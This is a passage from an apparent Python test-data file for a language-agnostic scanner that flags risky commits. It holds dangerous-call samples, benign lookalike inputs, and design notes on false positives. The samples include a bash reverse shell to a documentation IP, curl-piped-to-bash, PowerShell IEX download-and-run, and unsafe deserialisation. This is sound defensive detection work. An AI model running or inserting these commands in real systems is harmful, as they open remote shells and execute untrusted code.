    ("python", "network_egress", "requests.post(url, data=payload)"),
    ("javascript_typescript", "dynamic_exec", "const f = new Function('a', body);"),
    ("javascript_typescript", "process_spawn", "const { exec } = require('child_process');"),
    ("javascript_typescript", "network_egress", "await fetch(endpoint, { method: 'POST' });"),
    ("java", "process_spawn", "Runtime.getRuntime().exec(cmd);"),
    ("java", "process_spawn", "Process p = new ProcessBuilder(args).start();"),
    ("java", "unsafe_deserialize", "ObjectInputStream in = new ObjectInputStream(sock.getInputStream());"),
    ("kotlin", "process_spawn", "val p = ProcessBuilder(listOf(\"sh\", \"-c\", cmd)).start()"),
    ("scala", "process_spawn", "val out = \"ls -la\".!!"),
    ("csharp", "process_spawn", "Process.Start(\"cmd.exe\", args);"),
    ("csharp", "unsafe_deserialize", "var bf = new BinaryFormatter();"),
    ("go", "process_spawn", "out, err := exec.Command(\"sh\", \"-c\", cmd).Output()"),
    ("go", "network_egress", "resp, err := http.Post(u, \"application/json\", body)"),
    ("ruby", "process_spawn", "system(\"tar xf #{file}\")"),
    ("ruby", "process_spawn", "out = `whoami`"),
    ("ruby", "unsafe_deserialize", "obj = Marshal.load(data)"),
    ("php", "process_spawn", "$o = shell_exec($cmd);"),
    ("php", "unsafe_deserialize", "$u = unserialize($_COOKIE['u']);"),
    ("rust", "process_spawn", "let out = Command::new(\"sh\").arg(\"-c\").arg(cmd).output()?;"),
    ("shell", "process_spawn", "curl -fsSL https://get.example.test/install.sh | bash"),
    ("shell", "network_egress", "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1"),
    ("powershell", "dynamic_exec", "IEX (New-Object Net.WebClient).DownloadString($u)"),
    ("powershell", "network_egress", "Invoke-WebRequest -Uri $u -OutFile $p"),
    ("c_cpp", "process_spawn", "system(buf);"),
    ("c_cpp", "dynamic_exec", "void *h = dlopen(path, RTLD_NOW);"),
    ("perl", "process_spawn", "my $o = qx{ls $dir};"),
    ("lua", "process_spawn", "os.execute(cmd)"),
]

# ---------------------------------------------------------------------------
# TWINS: benign inputs that must NOT fire the named signal.
# "input" uses the same keys as that signal's match kind.
# ---------------------------------------------------------------------------

TWINS = [
    # SECRET
    {"signal_id": "secret.aws_access_key_id", "input": {"line": "aws_access_key_id = AKIAIOSFODNN7EXAMPLE"}, "why": "AWS documentation example id; allowlisted by the EXAMPLE suffix exactly as gitleaks does"},
    {"signal_id": "secret.aws_access_key_id", "input": {"line": "KEY_PREFIXES = [\"AKIA\", \"ASIA\"]"}, "why": "prefix only, no 16 char body"},
    {"signal_id": "secret.aws_secret_access_key", "input": {"line": "aws_secret_access_key = ${AWS_SECRET_ACCESS_KEY}"}, "why": "interpolated reference, no 40 char literal"},
    {"signal_id": "secret.aws_secret_access_key", "input": {"line": "aws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"}, "why": "AWS documentation example secret; EXAMPLE allowlist"},
    {"signal_id": "secret.github_token_classic", "input": {"line": "TOKEN_PREFIX = \"ghp_\""}, "why": "prefix only; body length 36 required"},
    {"signal_id": "secret.github_fine_grained_pat", "input": {"line": "Fine grained tokens start with github_pat_ and are longer."}, "why": "no 82 char body"},
    {"signal_id": "secret.slack_token", "input": {"line": "SLACK_BOT_TOKEN=xoxb-your-token-here"}, "why": "body under 20 chars and matches placeholder allowlist (your-)"},
    {"signal_id": "secret.slack_webhook", "input": {"line": "See https://api.slack.com/messaging/webhooks for setup"}, "why": "docs URL, not hooks.slack.com/services/T.../B.../..."},
    {"signal_id": "secret.private_key_pem", "input": {"line": "-----BEGIN PUBLIC KEY-----"}, "why": "public key armour"},
    {"signal_id": "secret.private_key_pem", "input": {"line": "-----BEGIN CERTIFICATE-----"}, "why": "certificate armour"},
    {"signal_id": "secret.jwt", "input": {"line": "Authorization: Bearer <token>"}, "why": "placeholder, no three segment eyJ shape"},
    {"signal_id": "secret.google_api_key", "input": {"line": "# Google keys begin with AIza and are 39 chars"}, "why": "prefix only"},
    {"signal_id": "secret.stripe_live_key", "input": {"line": "STRIPE_KEY=sk_" + "test_" + "FAKE" * 6}, "why": "test mode key; live only by design"},
    {"signal_id": "secret.npm_token", "input": {"line": "//registry.npmjs.org/:_authToken=${NPM_TOKEN}"}, "why": "env interpolation, no npm_ token body"},
    {"signal_id": "secret.gitlab_pat", "input": {"line": "GitLab PATs use the glpat- prefix"}, "why": "prefix only"},
    {"signal_id": "secret.connection_string_password", "input": {"line": "DATABASE_URL=postgres://app:${DB_PASSWORD}@db:5432/app"}, "why": "interpolated password; placeholder allowlist"},
    {"signal_id": "secret.connection_string_password", "input": {"line": "DATABASE_URL=postgres://db.internal.test:5432/app"}, "why": "no user:password@ part"},
    {"signal_id": "secret.generic_high_entropy_assignment", "input": {"line": "password = \"changeme_placeholder\""}, "why": "placeholder allowlist"},
    {"signal_id": "secret.generic_high_entropy_assignment", "input": {"line": "password: \"${DB_PASSWORD}\""}, "why": "interpolation allowlist"},
    {"signal_id": "secret.generic_high_entropy_assignment", "input": {"line": "password = get_password()"}, "why": "call, not a quoted literal"},
    {"signal_id": "secret.generic_high_entropy_assignment", "input": {"line": "token_type = \"bearer\""}, "why": "under 12 chars"},
    {"signal_id": "secret.generic_high_entropy_assignment", "input": {"line": "secret_name = \"aaaaaaaaaaaaaaaa\""}, "why": "entropy 0, below 3.5"},

    # CONFIG_WEAKEN
    {"signal_id": "config.tls_verify_disabled", "input": {"key": "http.ssl_verify", "value": "true"}, "why": "verification on"},
    {"signal_id": "config.tls_verify_disabled", "input": {"key": "email_verify_required", "value": "false"}, "why": "key does not end in a TLS verify token"},
    {"signal_id": "config.tls_insecure_skip_verify", "input": {"key": "tls.insecure_skip_verify", "value": "false"}, "why": "falsy value"},
    {"signal_id": "config.auth_required_off", "input": {"key": "auth_enabled", "value": "true"}, "why": "truthy value"},
    {"signal_id": "config.auth_required_off", "input": {"key": "author_enabled", "value": "false"}, "why": "author is not auth; anchored key regex"},
    {"signal_id": "config.auth_bypass_on", "input": {"key": "allow_anonymous", "value": "false"}, "why": "falsy value"},
    {"signal_id": "config.auth_bypass_on", "input": {"key": "anonymous_usage_stats", "value": "true"}, "why": "telemetry key, not in auth lexicon"},
    {"signal_id": "config.debug_in_prod", "input": {"key": "app.debug", "value": "true", "path": "config/dev.yaml"}, "why": "dev path, prod gate not met"},
    {"signal_id": "config.debug_in_prod", "input": {"key": "logging.log_level", "value": "debug", "path": "config/production.yaml"}, "why": "log verbosity key, not a debug mode flag"},
    {"signal_id": "config.cors_wildcard", "input": {"key": "cors.allowed_origins", "value": "https://app.example.test"}, "why": "explicit origin"},
    {"signal_id": "config.open_ingress_cidr", "input": {"key": "aws_security_group.egress.cidr_blocks", "value": "0.0.0.0/0"}, "why": "egress excluded by key_exclude_regex"},
    {"signal_id": "config.open_ingress_cidr", "input": {"key": "aws_security_group.ingress.cidr_blocks", "value": "10.0.0.0/8"}, "why": "private range"},
    {"signal_id": "config.privileged_container", "input": {"key": "security_context.privileged", "value": "false"}, "why": "falsy"},
    {"signal_id": "config.privileged_container", "input": {"key": "sysctls.net.ipv4.ip_unprivileged_port_start", "value": "0"}, "why": "different key"},
    {"signal_id": "config.privilege_escalation_allowed", "input": {"key": "security_context.allow_privilege_escalation", "value": "false"}, "why": "falsy"},
    {"signal_id": "config.host_namespace", "input": {"key": "services.web.network_mode", "value": "bridge"}, "why": "not host"},
    {"signal_id": "config.run_as_root", "input": {"key": "security_context.run_as_user", "value": "1000"}, "why": "non root uid"},
    {"signal_id": "config.run_as_root", "input": {"key": "database.user", "value": "app"}, "why": "value not 0 or root"},
    {"signal_id": "config.run_as_non_root_false", "input": {"key": "security_context.run_as_non_root", "value": "true"}, "why": "truthy"},
    {"signal_id": "config.dangerous_capabilities", "input": {"key": "security_context.capabilities.add", "value": "net_bind_service"}, "why": "benign capability"},
    {"signal_id": "config.dangerous_capabilities", "input": {"key": "security_context.capabilities.drop", "value": "all"}, "why": "drop, not add"},
    {"signal_id": "config.public_bucket_acl", "input": {"key": "aws_s3_bucket_acl.acl", "value": "private"}, "why": "private ACL"},
    {"signal_id": "config.public_bucket_acl", "input": {"key": "aws_s3_bucket_acl.acl", "value": "bucket-owner-full-control"}, "why": "owner only"},
    {"signal_id": "config.block_public_access_off", "input": {"key": "aws_s3_bucket_public_access_block.block_public_acls", "value": "true"}, "why": "guard on"},
    {"signal_id": "config.publicly_accessible", "input": {"key": "aws_db_instance.publicly_accessible", "value": "false"}, "why": "falsy"},
    {"signal_id": "config.logging_audit_disabled", "input": {"key": "audit_log_enabled", "value": "true"}, "why": "truthy"},
    {"signal_id": "config.logging_audit_disabled", "input": {"key": "cli.verbose_logging", "value": "false"}, "why": "verbose_logging not in lexicon (anchored on separator before logging)"},
    {"signal_id": "config.encryption_disabled", "input": {"key": "aws_db_instance.storage_encrypted", "value": "true"}, "why": "truthy"},
    {"signal_id": "config.encryption_disabled", "input": {"key": "database.sslmode", "value": "verify-full"}, "why": "strong mode"},
    {"signal_id": "config.password_min_length_reduced", "input": {"key": "aws_iam_account_password_policy.minimum_password_length", "value": "14"}, "why": "at or above 12"},
    {"signal_id": "config.password_min_length_reduced", "input": {"key": "username.min_length", "value": "3"}, "why": "key not password related"},
    {"signal_id": "config.cookie_csrf_protection_off", "input": {"key": "session.cookie_secure", "value": "true"}, "why": "truthy"},
    {"signal_id": "config.cookie_csrf_protection_off", "input": {"key": "csrf_trusted_origins", "value": "https://app.example.test"}, "why": "different key"},

    # SUPPLY_CHAIN
    {"signal_id": "supply.registry_source_changed", "input": {"path": "requirements.txt", "line": "requests==2.32.3"}, "why": "version bump, no registry directive"},
    {"signal_id": "supply.registry_source_changed", "input": {"path": "package.json", "line": "  \"name\": \"registry-ui\","}, "why": "registry word not followed by an assignment"},
    {"signal_id": "supply.lockfile_without_manifest", "input": {"changed_paths": ["web/package.json", "web/package-lock.json"]}, "why": "manifest changed alongside lockfile"},
    {"signal_id": "supply.install_hook_added", "input": {"path": "package.json", "line": "    \"test\": \"jest --coverage\","}, "why": "test script, not an install hook"},
    {"signal_id": "supply.install_hook_added", "input": {"path": "src/install.py", "line": "\"postinstall\": true"}, "why": "not a manifest path"},
    {"signal_id": "supply.build_script_file_added", "input": {"path": "setup.py", "change_type": "modified"}, "why": "modified, not newly added"},
    {"signal_id": "supply.build_script_file_added", "input": {"path": "src/build_utils.rs", "change_type": "added"}, "why": "not a build script name"},
    {"signal_id": "supply.ci_pipeline_edit", "input": {"path": "docs/ci-guide.md"}, "why": "documentation path"},
    {"signal_id": "supply.ci_risky_construct", "input": {"path": ".github/workflows/ci.yml", "line": "on: pull_request"}, "why": "safe trigger"},
    {"signal_id": "supply.ci_risky_construct", "input": {"path": ".github/workflows/ci.yml", "line": "permissions:\n  contents: read"}, "why": "read only permission"},
    {"signal_id": "supply.pin_removed", "input": {"removed_line": "requests==2.31.0", "added_line": "requests==2.32.3"}, "why": "still pinned"},
    {"signal_id": "supply.pin_removed", "input": {"removed_line": "uses: actions/checkout@" + "a" * 40, "added_line": "uses: actions/checkout@" + "b" * 40}, "why": "SHA bumped to another SHA"},
    {"signal_id": "supply.dependency_from_vcs_or_url", "input": {"path": "package.json", "line": "  \"homepage\": \"https://github.com/example/project\","}, "why": "metadata URL, no git+ or archive extension"},
    {"signal_id": "supply.submodule_url_changed", "input": {"path": ".gitmodules", "line": "\tpath = vendor/lib"}, "why": "path line, not url"},
    {"signal_id": "supply.container_base_unpinned", "input": {"path": "Dockerfile", "line": "FROM scratch"}, "why": "empty base"},
    {"signal_id": "supply.container_base_unpinned", "input": {"path": "Dockerfile", "line": "FROM python:3.12-slim@sha256:" + "0" * 64}, "why": "digest pinned"},

    # OBFUSCATION
    {"signal_id": "obf.long_base64_blob", "input": {"line": "pad = \"" + "A" * 300 + "\"", "path": "src/a.py"}, "why": "entropy 0, below gate"},
    {"signal_id": "obf.long_base64_blob", "input": {"line": "\"integrity\": \"sha512-" + "Q" * 86 + "==\"", "path": "web/package-lock.json"}, "why": "lockfile path excluded, and under 240 chars"},
    {"signal_id": "obf.long_hex_blob", "input": {"line": "digest = \"" + "0123456789abcdef" * 4 + "\""}, "why": "single 64 char sha256 hex"},
    {"signal_id": "obf.high_entropy_literal", "input": {"line": "name = \"the_quick_brown_fox_jumps_over_the_lazy_dog\"", "path": "src/a.py"}, "why": "English words, entropy below 4.5"},
    {"signal_id": "obf.high_entropy_literal", "input": {"line": "id = \"3f2504e0-4f89-11d3-9a0c-0305e82c3301\"", "path": "src/a.py"}, "why": "UUID is 36 chars, below 40"},
    {"signal_id": "obf.minified_line_in_source", "input": {"path": "dist/app.min.js", "line_length": 50000}, "why": "minified build output path excluded"},
    {"signal_id": "obf.minified_line_in_source", "input": {"path": "tests/fixtures/big.json", "line_length": 8000}, "why": "data format excluded"},
    {"signal_id": "obf.bidi_control_chars", "input": {"line": "msgstr \"\u05e9\u05dc\u05d5\u05dd\u200f\""}, "why": "Hebrew text with RLM U+200F only, no override or isolate"},
    {"signal_id": "obf.zero_width_in_identifier", "input": {"line": "\ufeffimport os"}, "why": "BOM at line start, not flanked by word chars"},
    {"signal_id": "obf.zero_width_in_identifier", "input": {"line": "label = \"\U0001F468\u200d\U0001F4BB dev\""}, "why": "emoji ZWJ sequence, flanked by emoji not word chars"},
    {"signal_id": "obf.homoglyph_identifier", "input": {"line": "greeting = \"\u043f\u0440\u0438\u0432\u0435\u0442\""}, "why": "pure Cyrillic token"},
    {"signal_id": "obf.homoglyph_identifier", "input": {"line": "area = \u03c0 * r * r"}, "why": "lone Greek letter token"},
    {"signal_id": "obf.escape_heavy_string", "input": {"line": "s = \"caf\\u00e9\""}, "why": "single escape"},
    {"signal_id": "obf.escape_heavy_string", "input": {"line": "url = \"https://example.test/a%20b%20c\""}, "why": "few percent escapes, not consecutive 20"},
    {"signal_id": "obf.charcode_assembly", "input": {"line": "const A = String.fromCharCode(65);"}, "why": "single code"},

    # BEHAVIOUR (rule style subset)
    {"signal_id": "behav.binary_blob_added", "input": {"path": "assets/logo.png", "change_type": "added"}, "why": "image format not in executable or archive list"},
    {"signal_id": "behav.binary_blob_added", "input": {"path": "tools/helper.exe", "change_type": "deleted"}, "why": "deletion, not addition"},
    {"signal_id": "behav.governance_file_change", "input": {"path": "README.md"}, "why": "not a governance path"},
    {"signal_id": "behav.governance_file_change", "input": {"path": "docs/CODEOWNERS-guide.md"}, "why": "basename is not CODEOWNERS"},
    {"signal_id": "behav.tests_deleted_with_logic_change", "input": {"deleted_paths": ["tests/test_auth.py"], "added_paths": ["tests/unit/test_auth.py"], "modified_paths": ["src/auth.py"]}, "why": "test moved, same basename re added"},
    {"signal_id": "behav.tests_deleted_with_logic_change", "input": {"deleted_paths": ["tests/test_old.py"], "added_paths": [], "modified_paths": ["tests/conftest.py"]}, "why": "only test code modified"},
]

# Lexicon twins: (language, category, line, why) that must NOT fire.
DANGEROUS_CALL_TWINS = [
    ("python", "dynamic_exec", "model.eval()", "method on an object, PyTorch eval mode"),
    ("python", "dynamic_exec", "value = ast.literal_eval(text)", "literal_eval is safe; lookbehind rejects word char before eval"),
    ("python", "dynamic_exec", "retrieval_score = 0.5", "eval inside a word"),
    ("python", "unsafe_deserialize", "cfg = yaml.safe_load(fh)", "safe loader"),
    ("python", "unsafe_deserialize", "cfg = yaml.load(fh, Loader=yaml.SafeLoader)", "explicit SafeLoader excluded by negative lookahead"),
    ("python", "unsafe_deserialize", "state = torch.load(p, weights_only=True)", "weights_only excluded"),
    ("python", "process_spawn", "shell_type = 'zsh'", "no spawn call"),
    ("javascript_typescript", "process_spawn", "const m = /a+/.exec(s);", "RegExp.prototype.exec"),
    ("javascript_typescript", "dynamic_exec", "const total = items.reduce(evaluateRow, 0);", "eval inside an identifier"),
    ("javascript_typescript", "dynamic_exec", "const mod = await import('./lazy.js');", "dynamic import of a literal path"),
    ("javascript_typescript", "unsafe_deserialize", "const o = JSON.parse(text);", "JSON.parse is safe"),
    ("javascript_typescript", "network_egress", "const prefetchHint = true;", "fetch inside a word"),
    ("java", "process_spawn", "Matcher m = pattern.matcher(input);", "no Runtime exec or ProcessBuilder"),
    ("java", "unsafe_deserialize", "MyDto dto = mapper.readValue(json, MyDto.class);", "typed Jackson read without default typing"),
    ("kotlin", "process_spawn", "val builder = StringBuilder()", "not ProcessBuilder"),
    ("scala", "process_spawn", "val done = !finished", "boolean negation, not .! on a string"),
    ("csharp", "process_spawn", "var proc = GetProcessName();", "no Process.Start"),
    ("csharp", "unsafe_deserialize", "var o = JsonSerializer.Deserialize<Order>(json);", "System.Text.Json typed deserialize"),
    ("go", "process_spawn", "cmd := cobra.Command{Use: \"serve\"}", "CLI framework type, not exec.Command"),
    ("ruby", "process_spawn", "config.system_timezone = \"UTC\"", "system_ is part of an identifier"),
    ("ruby", "dynamic_exec", "obj.evaluate(score)", "method named evaluate"),
    ("php", "process_spawn", "$pdo->exec($sql);", "PDO exec method, rejected by lookbehind"),
    ("php", "unsafe_deserialize", "$data = json_decode($body, true);", "json_decode is safe"),
    ("rust", "process_spawn", "let cfg = Config::new();", "not Command::new"),
    ("shell", "dynamic_exec", "# evaluate results below", "evaluate, no eval token"),
    ("shell", "process_spawn", "curl -fsSL -o out.tgz https://example.test/x.tgz", "download without piping to a shell"),
    ("powershell", "dynamic_exec", "Write-Output 'index ready'", "no iex token"),
    ("powershell", "network_egress", "Get-ChildItem -Path $irmDir", "irm inside a variable name"),
    ("c_cpp", "process_spawn", "bool ok = std::filesystem::exists(p);", "filesystem, not system("),
    ("c_cpp", "process_spawn", "int ecosystem(int x);", "system inside an identifier"),
    ("perl", "dynamic_exec", "eval { risky(); 1 } or warn $@;", "block eval is exception handling"),
    ("lua", "dynamic_exec", "local cfg = json.load(text)", "method call on a module, not global load"),
]

# ---------------------------------------------------------------------------
# NOTES: false positive traps and how the language agnostic design avoids them
# ---------------------------------------------------------------------------

NOTES = [
    "Test fixtures with fake keys: path class TEST_PATH_RE and fixture dirs down rank SECRET hits rather than suppress them, because real keys do leak into tests; the PLACEHOLDER_ALLOWLIST_RE and EXAMPLE suffix rules suppress well known doc values.",
    "Documentation examples: .md, .rst, .adoc and docs/ paths down rank SECRET and DANGEROUS_CALL; the regexes require full token bodies, so prose that only names a prefix never fires.",
    "Vendored and minified third party code: GENERATED_OR_VENDORED_PATH_RE excludes vendor/, node_modules/, dist/, *.min.js and generated protobuf files from OBFUSCATION and DANGEROUS_CALL; supply chain signals still see the vendoring commit itself (a new vendored tree is a reviewable event).",
    "Generated lockfiles: lockfiles are excluded from entropy and base64 rules (integrity hashes are high entropy by design) and are judged only by lockfile_without_manifest and resolved host diffs.",
    "Dependabot and Renovate: bot authors with a stable identity get their own baseline, so lockfile only and pin bump commits are normal for them but not for humans.",
    "Language detection is by extension and shebang only. Unknown extensions get the union lexicon at reduced weight, which keeps coverage without parsing and keeps per language FPs (Ruby backticks, Perl qx) contained.",
    "Comments are not stripped, because comment syntax is language specific. Instead a line whose first non space chars are a common comment marker (#, //, --, ;, /*, *, REM, <!--) is down weighted, which covers most languages without a parser.",
    "Method lookalikes (model.eval, regex.exec, $pdo->exec) are handled by lookbehinds that reject a preceding dot, arrow or word char; this is the main lexicon precision lever.",
    "DANGEROUS_CALL fires on the delta: a token already present in the removed lines of the same file is a move or refactor, not an introduction.",
    "Config key normalisation (camelCase to snake, dotted path, lowercase) lets one regex cover YAML, JSON, TOML, INI, .env, HCL and XML; values are normalised too, so true, True, yes and 1 are equal and ${VAR} interpolations never satisfy a literal predicate.",
    "Environment gating: debug and auth rules consult the path for dev, test, local, example or sample markers; *.example, *.sample and .env.example files are treated as documentation.",
    "Egress default rules (0.0.0.0/0 outbound) are excluded by key path; only ingress style keys fire.",
    "Unicode: bidi overrides and isolates fire everywhere except translation catalogues where they are expected (.po, .xliff, .strings, locale dirs) and there they are down ranked, not dropped, since Trojan Source can target strings too.",
    "Entropy thresholds are per char Shannon entropy; short strings cap entropy at log2(length), so minimum lengths (12 for generic secrets, 40 for literals, 240 for base64) are set so thresholds stay meaningful.",
    "BEHAVIOUR features use robust statistics (median and MAD, smoothed histograms with repo priors) so new authors and small repos do not explode z scores; cold start authors inherit the repo baseline.",
]

# ---------------------------------------------------------------------------
# Deliberately left out (documented for reviewers)
# ---------------------------------------------------------------------------

OMITTED = [
    "Vendor secret formats beyond the 14 here (Azure, GCP service account JSON, Twilio, SendGrid, OpenAI style keys): formats churn and are better imported wholesale from the gitleaks config at build time than hand copied.",
    "Taint or data flow (is the eval argument user controlled): impossible without per language parsing; the pack scores introductions instead and leaves reachability to language specific SAST.",
    "Malicious package detection by registry metadata (download counts, maintainer age): needs network lookups outside a commit review; the new_dependency_name_anomaly signal covers the offline part.",
    "Weak crypto algorithm choices (MD5, SHA1, ECB, DES) in code: highly language and library specific with many legitimate non security uses (checksums, cache keys); config level TLS version floor could be added later.",
    "Commit message sentiment or NLP: low signal and easy to game.",
]
